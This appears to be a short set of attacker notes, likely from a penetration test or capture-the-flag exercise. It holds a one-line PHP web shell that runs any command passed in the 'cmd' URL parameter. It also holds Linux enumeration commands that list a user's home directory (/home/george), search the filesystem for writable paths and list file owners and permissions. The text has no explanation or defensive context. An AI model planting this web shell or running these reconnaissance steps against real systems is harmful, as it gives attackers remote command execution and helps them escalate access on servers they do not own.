phpshell-
<?php echo system($_GET[‘cmd’]); ?>

ls -lAR /home/george
find / -writable 2>/dev/null


find /home -type f -printf "%M %u %g %p\n" 2>/dev/null | column -t
